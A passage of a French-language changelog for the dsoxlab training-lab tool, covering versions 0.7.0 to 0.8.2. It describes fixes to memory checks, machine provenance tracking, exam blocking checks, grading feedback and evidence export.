  restait invisible. Leurs `lab.yaml` sont corrigés côté catalogue, avec un
  garde-fou qui refuse qu'un lab nomme un hôte sans le déclarer.

  Le tag `v0.8.2` n'est pas déplacé : son entrée porte le décompte faux tel
  qu'il a été publié, avec la rectification datée en dessous. Cette version-ci
  est celle dont le journal est juste au tag.

## [0.8.2] - 2026-11-10

Un défaut, et il rendait un catalogue entier injouable sur une machine qui
pouvait pourtant jouer chacun de ses labs.

### Corrigé

- **`start <lab>` ne monte et ne compte plus que les hôtes de CE lab**
  (issue #358). Trois chemins raisonnaient sur le catalogue entier, jamais sur
  le lab joué :

  - `doctor` additionnait les `ram_mb` de **tous** les hôtes du `meta.yml`, et
    ce contrôle est **requis** dès qu'un hôte est déclaré ;
  - `start` lisait `rapport.failing()` et sortait en **code 2** ;
  - `_infra_prete` rendait faux dès qu'un hôte du catalogue n'avait pas
    d'adresse, **sans même sonder**, et `start` remontait alors tout le plan
    par un `provision` sans `--host`.

  Mesuré sur `kubernetes-dsoxlab-training`, qui déclare trois hôtes et
  10752 Mo : **59 de ses 66 labs ne visent qu'un seul hôte**, et aucun ne
  demande plus de 6656 Mo. Ajouter deux labs sur un troisième hôte rendait donc
  les **66** labs injouables sur une machine à 8 Go, alors qu'avant l'ajout les
  64 autres y passaient.

  > **Rectification du 2026-11-10, après mesure en VM.** Cette entrée annonçait
  > d'abord « 61 de ses 66 labs » et affirmait que « les cinq qui ont besoin du
  > worker le déclarent tous par un `roles` ». Les deux étaient faux, et la
  > seconde disait l'inverse du vrai. Le décompte comptait les `targets`
  > **alternatives**, celles que l'apprenant choisit par `--target`, comme des
  > hôtes requis simultanément, alors que seul `roles` déclare un besoin cumulé.
  > Compté cible par cible : **59** labs sur un hôte, **7** sur deux.
  >
  > Et ces sept ne déclaraient **pas** le worker dont ils se servent. Jusqu'à la
  > 0.8.1, `provision` montait tout le catalogue et ce défaut de déclaration
  > restait invisible ; la 0.8.2 l'a révélé en les faisant échouer sur
  > `ssh: connect to host 10.10.50.12: No route to host`. Les sept `lab.yaml` du
  > catalogue ont été corrigés, et un garde-fou y refuse désormais qu'un lab
  > nomme un hôte sans le déclarer. Le tag `v0.8.2` n'a pas été déplacé : seule
  > cette entrée est rectifiée.

  Le précédent qui gouverne la forme retenue : la portion **disque** du même
  contrôle avait déjà été ramenée à « informe sans conclure » (issue #209),
  parce que comparer un maximum théorique à une mesure peignait en rouge des
  installations qui provisionnent très bien. Le `doctor` lancé seul garde donc
  le total du catalogue, qui est l'information utile hors d'un lab ; c'est
  `start <lab>` qui restreint, parce que lui sait de quoi son lab a besoin.

- **La mémoire des hôtes déjà démarrés n'est plus comptée deux fois**
  (issue #358). Le contrôle compare le `MemAvailable` **du moment** à la
  demande, et cette offre a déjà baissé de ce que consomment les machines en
  marche. Un second `start` redemandait pourtant leur mémoire, et refusait
  donc en code 2 une infrastructure **déjà debout** sur un poste juste
  dimensionné. La demande ne porte plus que sur les hôtes du lab qui ne
  répondent pas encore.

### Modifié

- **`_hotes_a_monter` remplace `_infra_prete` comme primitive**, et elle
  **nomme** les hôtes au lieu de rendre un booléen. Deux questions en
  dépendent et doivent recevoir la même réponse : quoi provisionner, et quelle
  mémoire demander. `_infra_prete` reste, comme lecture booléenne.

- **`resoudre_target` sort de `VmRuntime`** et devient une fonction du module
  `runtimes.vm`. `start` doit savoir quels hôtes monter sans instancier un
  runtime ; si chacun refaisait la priorité de résolution, ils divergeraient en
  silence, et `start` monterait une machine que `run` n'utiliserait pas.

- **`Target.hosts()` répond à « de quelles machines ce lab a-t-il besoin ? »** :
  l'hôte primaire et ceux de ses `roles`, sans doublon et dans un ordre stable.
  Les rôles comptent autant que l'hôte primaire, et les ignorer sous-estimait
  le besoin d'un lab multi-hôtes.

- **`None` et `[]` cessent d'être confondus** dans la restriction. `None` veut
  dire « pas de restriction », donc tout le catalogue ; `[]` veut dire « ce lab
  ne demande aucun hôte », donc une demande nulle. Un lab `shell` est dans ce
  second cas, et la première version du correctif lui faisait réclamer les
  10752 Mo du catalogue pour des VM qu'il ne monte jamais. Des FQDN dont aucun
  n'est au catalogue retombent, eux, sur le catalogue entier : annoncer
  « 0 Mo requis » serait vert sur n'importe quelle machine.

## [0.8.1] - 2026-11-09

Sept issues relevées sur la 0.8.0 : six défauts, et une fonctionnalité.

Cinq des six défauts sont la même faute : deux chemins du moteur disaient deux
choses différentes du même fait, et chacun, mesuré seul, donnait le résultat
qu'on attendait de lui. La fonctionnalité répond, elle, à une question qu'aucune
commande ne savait traiter : d'où vient cette machine ?

### Ajouté

- **`dsoxlab infra origin` dit d'où vient une machine provisionnée** : quel
  catalogue, et depuis quel répertoire (issue #345). La question se posait
  devant un `virsh list --all` sans qu'aucune commande n'y réponde : le
  répertoire d'état donne le `repo.id` mais jamais le chemin du clone, et
  `catalogue-actif` est un pointeur mutable, donc une preuve d'origine qui n'en
  est pas une. Lecture seule, et sans catalogue : la commande répond depuis
  n'importe où, y compris `/`, ce qui est tout son objet. `--all` liste ce qui
  est consigné sur la machine, `--provider` tranche entre deux homonymes, et
  `--json` rend le même document pour un appelant automatisé.
- **La provenance est écrite à deux endroits, et c'est voulu.** Un index local
  par catalogue (`~/.local/state/dsoxlab/<catalog-id>/provenance.json`, schéma
  `dsoxlab-provenance-v1`, écriture atomique — un fichier par dépôt parce que le
  verrou d'écriture de dsoxlab l'est aussi), **et** les métadonnées de la
  ressource elle-même : un bloc `<metadata>` sous un namespace dsoxlab côté
  libvirt, des clés de configuration dans l'espace `user` côté Incus. Le second
  est celui qui répond encore quand l'état local a disparu, et c'est le seul des
  deux qui voyage avec la machine. Mesuré : index effacé, `dsoxlab infra origin`
  répond toujours, en disant qu'il a lu la ressource.
- **Le chemin consigné est celui DU provisionnement, et il n'est jamais
  réécrit.** C'est ce qui en fait une preuve plutôt qu'un pointeur. Un clone
  déplacé ou supprimé ne corrige donc pas l'origine : la commande affiche le
  chemin tel qu'il a été consigné, suivi de son état (présent, ou disparu), et
  nomme au conditionnel un catalogue de même `repo.id` trouvé ailleurs. Une
  machine ajoutée à un `meta.yml` déjà monté reçoit sa propre date, et non celle
  des premières.
- `destroy` retire de l'index ce qu'il a **réellement** détruit. Le code n'est
  atteint qu'après le contrôle des orphelins, qui sort en 6 s'il en reste : une
  machine encore debout garde donc sa trace, et c'est précisément celle dont on
  cherchera l'origine.

#### Ce que les providers permettent, mesuré avant d'écrire une ligne de template

Terraform 1.16.1, le 2026-11-09, parce que l'issue le demandait et parce que le
provider libvirt a déjà échoué sur une relecture de XML (issue #234) :

- `dmacvicar/libvirt` **0.9.7** accepte du XML brut dans `libvirt_domain.metadata`
  et le pose dans `<metadata>`. Relu **sans Terraform** par
  `virsh metadata <domaine> <namespace>`, et un second plan ne rend aucun
  changement.
- `lxc/incus` **0.5.1** sur un serveur Incus **7.2** accepte les clés `user.*`,
  relues par `incus config get` ou `incus query`, qui rend aussi le projet. Le
  plan reste stable bien que `config` soit à la fois `optional` et `computed`.
- **Le piège, trouvé par un provision réel et non par le banc** : le provider
  libvirt échoue sur **toute** mise à jour in-place d'un domaine en marche, son
  `.id` passant de 21 à 22 entre l'envoi et la relecture (« Provider produced
  inconsistent result after apply »). Un banc sur domaine arrêté ne le voit pas.
  Conséquence de conception : la provenance doit être **stable** entre deux
  applies, donc la ressource est relue avant d'être réécrite. Sans cela, il
  suffisait d'effacer l'index pour rendre le dépôt improvisionnable.

### Corrigé

- **`submit` sort désormais en 1 quand la soumission n'est pas reçue** (issue
  #349). Sur une épreuve refusée, il affichait le refus puis sortait en **0**,
  là où `check` sortait en 1 sur le même lab : une CI qui enchaîne `submit` ne
  pouvait détecter le refus qu'en analysant une prose traduite. Trois cas valent
  1, et c'est exactement le contrat de `check` : une épreuve refusée, des tests
  en échec sur un lab ordinaire, et une exécution qui n'a rien pu mesurer, qui
  n'inscrit même pas de tentative. Documenté dans `docs/exit-codes.fr.md`.
- **Un critère non évalué porte sa mention sur un lab guidé aussi** (issue
  #350). Sur la politique `full`, un critère que la machine n'a pas pu vérifier
  (fixture en erreur, erreur de collecte) était rangé avec les tests ratés, sous
  une croix rouge et sans un mot : l'apprenant ne pouvait pas distinguer « votre
  travail est faux » de « la vérification n'a pas pu se faire », alors que les
  deux réactions attendues sont opposées. Il s'affiche désormais avec son `?` et
  sa mention, après les échecs et sous le même titre, comme le faisaient déjà
  `first-line` et `verdict`. Les tests d'un critère déclaré sont retirés de la
  liste des échecs, pour qu'une même vérification bloquée ne se dise pas deux
  fois de deux façons.
- **`reset` arrête puis recrée les services du lab** (issue #351). Il se décrit
  comme « clean + start », mais ne touchait pas aux conteneurs déclarés par
  `runtime.services`, que `clean` arrête : sur un lab à services, un apprenant
  qui remettait tout à zéro repartait d'une base qu'il avait peuplée au tour
  précédent, et son lab « neuf » ne ressemblait pas à un premier `run`. L'arrêt
  et la recréation précèdent la préparation, pour qu'un `setup.yaml` ne parle
  jamais à un service absent. Le cycle de vie complet est décrit dans
  `docs/contract-v1.fr.md`.
- **Un lab `vm` sans `setup.yaml` ou `cleanup.yaml` dit sa phrase, et rien
  autour** (issue #352). `runtimes/vm.py` levait une `FileNotFoundError` dont le
  message était déjà complet ; faute de `filename`, le filet générique de
  `_socle` ne pouvait que le replier dans « Fichier introuvable : « … » », et
  l'apprenant lisait un message emballé dans un autre. C'est une `RuntimeError`
  désormais, que `run`, `clean` et `reset` attrapent tous les trois : la phrase
  du contrat, préfixée de `✘`, et le code 2.
- **Les tirets cadratins des libellés construits par le code ont disparu**
  (issue #353, suite de #333). #333 avait nettoyé les chaînes de `fr.py` ; il en
  restait dans les libellés composés **hors** des tables de traduction, qui
  s'affichent dans les deux langues : le titre du panneau de `status`, la règle
  de `challenge`, la fiche de `show`, l'en-tête d'une section de cours, les
  lignes de diagnostic d'hôte et d'URL, et le récapitulatif d'une tâche ansible
  en échec. `en.py` n'avait jamais été traité, et `fr.py` gardait quatre
  « espace virgule » laissés par le remplacement précédent. La ponctuation des
  deux titres qui mêlent un libellé traduit et un identifiant appartient
  désormais à la traduction, et non au code : elle ne peut plus produire un
  `Lab state : lab` anglais.
- **`destroy` réclame `--yes` au lieu de répondre « Aborted. »** (issue #354).
  Lancé sans terminal et sans `--yes`, il affichait sa question puis deux mots
  sans sujet ni geste, et sortait en 1. Ses deux questions passent désormais par
  les helpers que `clean` et `reset` utilisent déjà : la confirmation de la
  destruction nomme la cause et `--yes` puis sort en 2, et le retrait des
  machines restées sur l'hyperviseur, dont le « non » est une suite normale, dit
  pourquoi personne n'a pu répondre et sort en 6 avec la commande qui les
  retire. Un « oui » deviné y dé-définirait des domaines homonymes que rien ne
  garantit être ceux de ce dépôt.

### Modifié

- L'aide de `-v` dit qu'il s'agit d'une option **globale**, qui se place avant
  la commande : `dsoxlab check <lab> -v` répond « No such option: -v » en code 2
  (issue #355).

### Documentation

- `docs/learner.fr.md` et sa version anglaise décrivent ce que `check` montre
  selon le type de lab (`full`, `first-line`, `verdict`), le fait qu'une épreuve
  ne rende rien de plus même avec `-v` ou `--json`, l'état « non évalué » d'un
  critère, le cas « rien n'a été mesuré, rien n'est enregistré », et la place de
  `-v` (issue #355).
- `docs/machine-output.fr.md` et sa version anglaise disent qu'`observation` ne
  porte que la **première ligne** du message de l'auteur, bornée à
  280 caractères, **même sur un lab `full`** : l'écran et l'export ne disent pas
  la même chose, et c'est voulu.

### Tests

- `tests/test_lot_0_8_1.py` défend les quatre incohérences de comportement, avec
  un contre-exemple par famille. Chacun de ces tests échoue sur le code de la
  0.8.0, ce qui a été vérifié avant de les retenir.
- `tests/test_ponctuation_des_libelles.py` refuse tout tiret long dans un
  littéral de chaîne **utilisé comme valeur** de `src/dsoxlab/`, par l'arbre
  syntaxique et non par `grep` : une docstring n'atteint aucun écran, et un
  contrôle qui les relèverait serait rouge en permanence. Un témoin vérifie que
  la mesure sait refuser.
- Deux simulacres de tests voisins désignaient `cli._validation._run_check`,
  que `submit` n'appelle pas : le patch était inerte et ces tests passaient sur
  « rien n'a été collecté », jamais sur les 40/100 qu'ils annonçaient. Le
  commentaire qui les accompagnait nommait déjà le piège, et pointait la
  mauvaise cible.

## [0.8.0] - 2026-11-09

### Ajouté

- **Le moteur produit désormais un rapport structuré interne de chaque
  exécution de `check`, sans aucun changement visible** (lot A de l'issue
  #336). Un plugin pytest embarqué dans la roue
  (`dsoxlab/rapport_pytest/dsoxlab_rapport.py`, bibliothèque standard et pytest
  seulement, aucun import de `dsoxlab`) est chargé par `-p dsoxlab_rapport`
  depuis un répertoire placé en tête du `PYTHONPATH` du sous-processus, ce qui
  couvre les quatre façons dont `resolve_pytest_cmd` peut lancer pytest. Il
  écrit une ligne JSONL par phase de test dans un répertoire temporaire que
  `check` retire ensuite. Les deux chemins d'exécution de `check_lab` (capture
  en bloc et flux) le passent et relisent le rapport dans un nouveau
  `CheckResult.criteres`.
- **Un résultat par critère**, `ResultatDeCritere` : un identifiant (le nodeid
  pytest privé de son chemin de fichier, assaini en lettres, chiffres et
  `_ . : [ ] -`, 128 caractères au plus ; deux cas paramétrés en échec donnent
  deux critères ; deux tests homonymes dans deux fichiers retrouvent leur chemin
  assaini pour rester distincts), le nodeid complet, la phase, un état
  (`satisfied`, `unsatisfied`, `not_evaluated`), l'origine du message et le
  message de l'auteur quand il existe. Une erreur de fixture ou de collecte
  vaut `not_evaluated`, jamais `unsatisfied` ; un échec au teardown d'un test
  réussi reste `satisfied` avec la mention `teardown_error`. Le message de
  l'auteur est celui écrit dans l'`assert` ou dans `pytest.fail`, coupé avant
  l'explication de pytest ; le texte d'une exception technique n'est jamais
  conservé, et ne peut donc pas atteindre un apprenant par accident.
- `CheckResult.criteres` vaut `None` quand le rapport est absent, tronqué ou
  illisible : inconnu n'est pas « zéro critère », et `check` garde alors le
  chemin texte qu'il a toujours eu. Si un lanceur masque le plugin à pytest,
  l'exécution est rejouée sans lui, au lieu de transformer une mesure en panne.
- **Chaque tentative enregistrée garde désormais de quoi être relue plus
  tard** (lot B de l'issue #336) : `attempt_id` (uuid4), `lab_digest` (16
  caractères hexadécimaux d'un SHA-256 de `lab.yaml`, de `challenge/tests/**` et
  de `challenge/hints.yaml`, indépendant de git, caches exclus),
  `catalog_revision` (la révision au moment du check, et non plus seulement à
  l'export), `criteria` (un résultat par critère, avec le message de l'auteur et
  jamais un texte technique) et `hints_seen` (les indices pris, avec leur `id`
  lu dans `hints.yaml`, copiés sur la ligne parce que `reset` efface les
  demandes). Cinq colonnes nullables ajoutées par la migration additive
  existante ; une base 0.7.3 se relit comme avant et ses lignes donnent `NULL`,
  c'est-à-dire inconnu.
- **L'export les porte, par extension compatible de `dsoxlab-evidence-v1`**
  (lot C) : `attempt_id`, `lab_digest`, `catalog_revision`, `not_evaluated`,
  `hints_seen` et `criteria` sur chaque ligne, tous à `null` sur une ligne écrite
  avant la 0.8.0. Le nom du schéma ne change pas, aucun champ existant ne change
  de sens et `catalog.version` garde le sien. Chaque valeur est revalidée à la
  lecture (identifiants réduits aux lettres, chiffres et `_ . : [ ] -`, 128
  caractères au plus ; observations de 280 caractères au plus ; aucun
  identifiant de test avec chemin, aucun texte technique). `scores --json`
  est inchangé (`push` est traité plus bas).
- **`lab.yaml` accepte `criteria:` et `feedback:`** (lot D de l'issue #336).
  `criteria` est une liste facultative de `{id, tests, label}` : les tests
  regroupés sous un `id` déclaré forment un seul critère, satisfait seulement
  si tous le sont (libellés dans `lab.yaml` pour l'anglais et dans
  `lab.<lang>.yaml`, appariés par `id`). Sans elle, un critère par test, comme
  avant. `feedback` vaut `full`, `first-line` ou `verdict` et règle ce que
  `check` montre d'un critère raté : `full` par défaut pour un `lab` (sortie
  **strictement inchangée**), `first-line` pour un `challenge`, `verdict` pour
  un `capstone` ou tout lab avec `exam_passing_score`. Avec `first-line`,
  `check` montre le libellé du critère, son verdict et la seule première ligne
  du message de l'auteur, pour que le geste de réparation écrit sur les lignes
  suivantes ne soit pas donné ; avec `verdict`, aucun message. Un critère qui
  n'a pas pu être évalué s'affiche *non évalué : vérification impossible*,
  jamais comme non satisfait. L'`observation` exportée suit la même politique
  (première ligne de 280 caractères au plus, `null` pour `verdict`).
  `validate-structure` refuse un id invalide ou en double, un critère sans
  test, un nom de test qui ne correspond à aucune fonction, un test revendiqué
  par deux critères et un `feedback` inconnu. Contrat, schéma JSON et docs mis à
  jour. **Changement de comportement** : un `challenge` sans `feedback:` ne
  montre plus que la première ligne ; écrire `feedback: full` garde l'ancien
  affichage.
- **Un test sauté n'est plus « non évalué ».** Dans `criteria`, `skip` et
  `xfail` donnent l'état `skipped` ; `not_evaluated` se limite aux vérifications
  bloquées (erreur de fixture, erreur de collecte), pour que le site puisse le
  présenter comme « vérification bloquée par l'environnement ». Dans l'export,
  `not_evaluated` est alors un sous-ensemble de `failed_checks` (une erreur de
  collecte, qui n'a pas de nom de test, garde son identifiant).
- **`push` porte aussi la tentative** (lot E) : `attempt_id`, `lab_digest`,
  `not_evaluated` (20 noms au plus), `hints_seen` (20 au plus) et `criteria`
  réduit à `{id, state}` (40 au plus ; au-delà `null`, jamais une liste
  tronquée). La lecture est tolérante et n'ajoute aucun motif d'écart : un champ
  mal formé devient `null`. La fusion garde le triplet catalogue, lab, date pour
  clé ; une ligne qui porte un `attempt_id` remplace la même tentative détenue
  sans identifiant, jamais l'inverse, et deux lignes de même `attempt_id` mais
  de dates différentes restent deux. Le portail lit ce magasin comme une valeur
  opaque et ne refuse pas une section pour des clés nouvelles dans les lignes ;
  le navigateur, qui relit le magasin par liste blanche, le réécrit sans les
  nouveaux champs tant que le site n'est pas à jour, et le `push` suivant les
  rétablit : une perte temporaire de détail côté navigateur, jamais un magasin
  vidé. Limites de taille : voir plus bas.
- **`push` allège ce qu'il envoie avant de refuser pour la taille.** Le portail
  limite les preuves à 1 500 000 octets bruts et 350 000 compressés (mesurés sur
  la charge, où le magasin est une chaîne échappée). Avec le détail de la 0.8.0,
  une ligne typique pèse environ 1 560 octets au lieu de 630, donc environ 960
  tentatives tiennent au lieu de 2 380. Les plus anciennes d'abord,
  `criteria` puis `hints_seen` puis `not_evaluated` passent à `null`, seulement
  autant qu'il le faut : jamais une liste tronquée, jamais une ligne retirée,
  jamais un champ v1, jamais la base locale. `push` dit combien de tentatives
  anciennes sont parties sans leur détail. À la fusion, la ligne la plus riche
  gagne pour un même `attempt_id` (une ligne allégée n'écrase jamais un détail
  que le compte porte), donc un second `push` n'écrit rien. Au-delà d'environ
  2 380 tentatives, même allégé au maximum, `push` refuse encore et nomme la
  limite.
- **Une épreuve ne donne rien, pas même avec `-v`.** Sur un lab en `verdict`
  (un `capstone`, ou tout lab avec un `exam_passing_score`), `dsoxlab -v check`
  n'affiche plus la sortie brute de pytest : seulement le verdict par critère et
  une ligne qui dit que le détail n'est pas disponible. Dans `check --json`,
  `output` est vide et le nouveau `output_withheld` vaut `true` ; `check --json`
  porte désormais aussi `failed_checks` et `criteria` (sans observation en
  `verdict`). Seul un `feedback: full` ou `first-line` explicite ouvre une
  épreuve. `-v` et `output` sont inchangés sur les labs `full` et `first-line`.
- **`criteria[].lessons`** (facultatif, une à cinq URL de leçons au format de
  `doc_url`, `lab.yaml` seulement) : où le site envoie l'apprenant réviser un
  critère une fois un résultat envoyé. `validate-structure` contrôle la forme,
  les doublons, une liste vide et plus de cinq entrées, sans requête réseau. Le
  moteur ne les affiche ni ne les exporte jamais.
- **`transfer_of`** (facultatif, `lab.yaml` seulement ; issue blog-roadmap #145,
  côté moteur) : l'identifiant d'un autre lab du même catalogue dont ce lab est
  une variante de transfert (même capacité, avec le contexte, une contrainte ou
  le diagnostic changé). Une variante est un lab ordinaire (`lab`, `challenge`,
  `capstone`) : aucun nouveau `lab_type`, aucune note en texte libre.
  `validate-structure` refuse un identifiant invalide, une cible absente du
  catalogue, un lab qui se cible lui-même, une cible qui est elle-même une
  variante (une famille est un lab d'origine et ses variantes, jamais une
  chaîne) et un lab `validation` d'un côté ou de l'autre (`content_transfer_*`,
  messages EN et FR, listés dans le guide auteur). `show --json` et
  `list-labs --json` exposent `transfer_of` (`null` si absent), et `show`
  affiche « Variante de transfert de : <id> ». Le schéma JSON, les clés connues
  et les documents du contrat portent le champ.

### Inchangé

- Une variante garde son propre identifiant et ses propres résultats : la base,
  l'export, le push et le score sont inchangés, et la relation ne transforme
  jamais un lab guidé en preuve. Un catalogue sans `transfer_of` produit les
  mêmes sorties qu'avant, au champ `transfer_of: null` près dans l'objet lab.

- Le score, `failed_checks`, `blocking_failed`, ce que `check` affiche,
  `scores --json` et tous les codes de sortie. Seuls ce qui est enregistré et
  exporté lit le nouveau rapport, comme décrit plus haut.

## [0.7.3] - 2026-11-03

### Corrigé

- **Un refus d'épreuve se dit désormais une fois, et aucune coche verte ne le
  referme.** La 0.7.0 avait ajouté une ligne nommant le contrôle bloquant ; la
  0.7.1 en a ajouté une seconde pour corriger un motif faux, sans retirer la
  première. Mesuré sur la VM avec la 0.7.2, un refus affichait le refus **deux
  fois**, en deux formulations, « corrigez-la, puis soumettez à nouveau »
  **trois** fois avec la ligne de score, et se refermait sur
  `✔ Tentative sauvegardée. Vous pouvez enchaîner avec dsoxlab run <lab>…`,
  en vert, ce qu'un débutant lit comme une réussite. Les deux versions ont été
  mesurées chacune sur sa fonction, et jamais sur ce que l'apprenant voit. Les
  deux lignes fusionnent en une, qui porte le pourcentage, le seuil, le fait
  qu'il est franchi et le nom des contrôles bloquants ; la ligne de clôture
  perd la couleur du succès et nomme ce qu'il reste à faire ; et la ligne de
  score se tait sur un refus, là où elle disait « soumettez à nouveau **si
  besoin** », alors que c'est nécessaire.
- **La relation entre le score et le seuil se calcule, elle ne se suppose pas.**
  Ce piège a mordu trois fois, toujours de la même façon : un message qui
  **énonce** une comparaison au lieu de la faire. La 0.7.0 écrivait « 80 % du
  barème, **sous** le seuil de 75 % » devant un seuil franchi ; la 0.7.1 l'a
  corrigé en figeant l'autre sens ; et la première écriture de cette version
  affichait donc, relevé sur la VM, « vous obtenez **20 %** du barème, ce qui
  **franchit** le seuil de 75 % ». Un refus sur contrôle bloquant arrive
  au-dessus comme en dessous du seuil : le message choisit désormais sa
  formulation sur `pct >= seuil`, et le cas inférieur dit que **deux** choses
  manquent, sans quoi l'apprenant corrige l'exigence et reste recalé sur son
  total.

- **Le nom lu dans la sortie pytest est celui de la fonction, et non celui de sa
  classe.** Le nodeid était lu par `::(\w+)`, qui prend le **premier** segment :
  un test rangé dans une classe rendait le nom de la classe. La conséquence
  silencieuse est la plus grave : un `exam_blocking_checks` nommant un tel test
  n'aurait jamais correspondu, et l'exigence critique aurait été **désarmée sans
  un mot**, ce qui est exactement le défaut que ce champ existe pour fermer.
  Mesuré sur la sortie réelle de pytest, pour les trois formes de test.
- **Le message d'assertion n'est plus perdu sur un test paramétré ou rangé dans
  une classe.** L'en-tête de section `FAILURES` prend trois formes
  (`Classe.test`, `test`, `test[cas]`), et le motif n'en reconnaissait qu'une :
  les deux autres ne correspondaient à rien, leur message était donc écarté. Ce
  n'était pas théorique : trois labs du catalogue emploient `parametrize`, et le
  message perdu est la phrase bilingue que l'auteur du lab a écrite pour
  l'apprenant. Un test paramétré rend désormais le message du **premier** cas en
  échec.
- **`clean` et `reset` hors terminal disent pourquoi, au lieu d'« Aborted ».**
  `typer.confirm(abort=True)` répondait deux mots, sans sujet et sans geste, et
  rien ne nommait `--yes`, qui est la réponse. Une CI ou un
  `dsoxlab clean < /dev/null` lisait un refus dont la cause n'était nulle part.
  Le message nomme la raison et l'option, et le code de sortie vaut 2.

### Retiré

- La clé `exam_blocking_failed`, dans les deux langues : son contenu est fondu
  dans le message de refus unique. Un test empêche son retour.

## [0.7.2] - 2026-11-02

### Ajouté

- **La preuve poussée au compte dit désormais qu'une épreuve est refusée, et
  pourquoi.** `push` portait `failed_checks` mais ni `blocking_failed` ni le
  verdict : un apprenant qui passe par son compte ne voyait jamais qu'une
  épreuve était refusée sur son exigence critique, alors que `submit` et
  l'export le savaient. C'était une moitié de chaînon.

  Deux champs, et ils ne sont pas de même nature. `blocking_failed` est une
  **mesure**, comme `failed_checks`, sous les mêmes bornes et le même
  nettoyage. `exam_passed` est un **verdict calculé**, et le premier jugement
  que cette preuve transporte : tous ses autres champs sont des faits bruts.
  Il est donc calculé une seule fois, côté moteur, par `exam_verdict`, et le
  portail le lit sans le recalculer. Deux calculs finiraient par diverger, et
  l'apprenant verrait deux verdicts pour une seule tentative.

  **« Inconnu » n'est pas « rien ».** Une tentative enregistrée avant la
  0.7.0 n'a ni l'un ni l'autre : les colonnes n'existaient pas. Ses champs
  partent à `null`, jamais à `[]`, qui affirmerait qu'aucun contrôle bloquant
  n'a échoué, ni à `false`, qui affirmerait un refus. La distinction se
  tranche sur le compte des tests : une liste vide avec un sans-faute est
  exacte, une liste vide avec un compte incomplet est inconnue.

  Le `schema` de la preuve reste à **1** : les champs sont additifs, et
  aucune de leurs formes ne peut faire écarter une ligne, mesuré sur une
  liste, une liste vide, un champ absent, une chaîne, un entier et un
  dictionnaire.

## [0.7.1] - 2026-11-02

### Corrigé

- **Un refus sur contrôle bloquant n'accuse plus le score.** Mesuré sur une VM
  avec la 0.7.0, sur une épreuve à 80 pour un seuil de 75 dont le seul
  contrôle bloquant échouait :

  ```
  ✘ Un contrôle bloquant a échoué, donc l'épreuve est refusée quel que soit
    le total : …
  ✘ Examen échoué : 80 % du barème, sous le seuil de 75 %.
  ```

  80 n'est pas sous 75. La seconde ligne attribuait le refus au score, qui
  était largement suffisant, et un apprenant qui la lit part chercher des
  points qu'aucun point ne lui rendra.

  C'est la faute même que cette fonctionnalité corrige, retournée : le moteur
  disait « reçue » quand il fallait refuser, puis il a refusé en motivant
  faux. Un refus sur contrôle bloquant le dit désormais, donne le pourcentage
  obtenu, et n'invoque plus un seuil qui est franchi.

## [0.7.0] - 2026-11-02

### Ajouté

- **Un contrôle bloquant en échec refuse l'épreuve, quel que soit le total.**
  Un lab qui évalue peut déclarer `exam_blocking_checks`, les noms des tests
  qu'aucune note ne compense, et `submit` refuse l'épreuve dès que l'un d'eux
  échoue, en le nommant. Mesuré avant le changement, sur le catalogue
  conteneurs : ses douze épreuves annoncent toutes une exigence « qu'aucun
  total ne compense », et le moteur ne connaissait pas cette notion. Quatre
  contrôles sur cinq donnent 80, et 80 passait un seuil de 75 : une épreuve
  dont le seul contrôle critique échouait était donc **reçue**. La promesse
  était écrite sur toutes les pages, et le moteur disait le contraire.

  L'exigence se déclare dans le contrat plutôt que par un marqueur pytest, et
  c'est une mesure qui l'a décidé, pas un goût : le moteur lance pytest par
  quatre voies différentes (`resolve_pytest_cmd`), et un greffon passé par `-p`
  ne serait chargé que dans l'une d'elles. Il aurait donc été silencieusement
  inopérant trois fois sur quatre.

  `validate-structure` refuse un nom qui ne correspond à aucun test, car un
  test renommé désarmerait l'exigence en silence, et refuse le champ sur un
  type de lab qui ne note personne, comme il le fait déjà pour un seuil.

### Modifié

- **`progress` ne déclare plus validé ce que `submit` a refusé.** Mesuré : une
  tentative, 0 sur 100, contrôle critique en échec, et `challenge_validated`
  rendait vrai. Le champ valait « une note existe », sans regarder ni la note,
  ni le seuil, ni le contrôle bloquant : soumettre une fois, fût-ce à zéro,
  validait l'épreuve.

  Le défaut est antérieur au contrôle bloquant et plus large que lui, mais il
  le contredit frontalement, et une fonctionnalité dont une autre commande dit
  le contraire n'est pas livrée. Une épreuve est désormais validée quand UNE
  tentative a franchi son seuil sans contrôle bloquant en échec. Une
  tentative, et non la meilleure au sens du score : un 80 avec un blocage ne
  vaut pas un 76 sans, et un apprenant qui réussit puis rejoue et rate n'a pas
  désappris.

  `validated` continue de compter les labs ordinaires ayant une note. Ceux-là
  ne déclarent pas de seuil, donc il n'existe pas de barre à franchir, et en
  inventer une ici changerait la progression affichée de tous les apprenants
  sur un jugement que personne n'a pris.

- **L'export et la preuve disent désormais ce qu'il faut réviser.** Un verdict
  exact qui ne nomme rien laisse l'apprenant devant « 3 sur 5 », et le portail
  sans rien à proposer. Chaque tentative consigne maintenant les noms des
  contrôles qu'elle a ratés, et l'export JSON comme la preuve poussée au
  portail les portent, en deux champs distincts : `failed_checks`, tout ce qui
  a échoué, et `blocking_failed`, le sous-ensemble qui refuse l'épreuve. Les
  confondre priverait le lecteur de la hiérarchie.

  **Cela sert tous les labs, pas seulement les douze épreuves.** Un lab qui ne
  déclare aucun contrôle bloquant nomme quand même ce qu'il a raté, et les 78
  autres cessent donc d'être muets sur ce à quoi revenir.

  Le `schema` de la preuve reste à **1**, et c'est délibéré : le monter
  garantirait le refus par un portail qui ne connaît que 1, c'est-à-dire
  exactement le cas destructeur que ce module existe pour éviter. Une seule
  ligne écartée lui fait rendre un magasin vide, donc effacer l'historique
  affiché de l'apprenant, sans message. Le champ est donc additif, borné à
  vingt noms, et aucune de ses formes ne peut faire écarter une ligne : mesuré
  sur une liste, une liste vide, un champ absent, une chaîne, un entier et un
  dictionnaire.

- **Le verdict est persisté, donc `scores` et l'export JSON ne contredisent
  plus `submit`.** `exam_verdict` est appelé à quatre endroits, dont deux
  relisent l'historique SQLite, où les tests échoués n'étaient pas consignés.
  Sans colonne, la même tentative se serait lue « recalée » sous `submit` et
  « reçue » sous `scores`. La table `results` gagne `blocking_failed`, ajoutée
  par une migration additive : `CREATE TABLE IF NOT EXISTS` ne touche pas une
  table existante, donc sans elle toute écriture aurait levé `no such column`
  sur la machine de quelqu'un qui joue des labs depuis des mois. Une ligne
  écrite avant cette version ne porte aucun blocage, et son verdict retombe sur
  le seul score : on ne sait pas, et deviner déclarerait recalée une tentative
  qui ne l'a jamais été.

- **`exam.passed` de l'export JSON dit la vérité.** Il venait du seul score, et
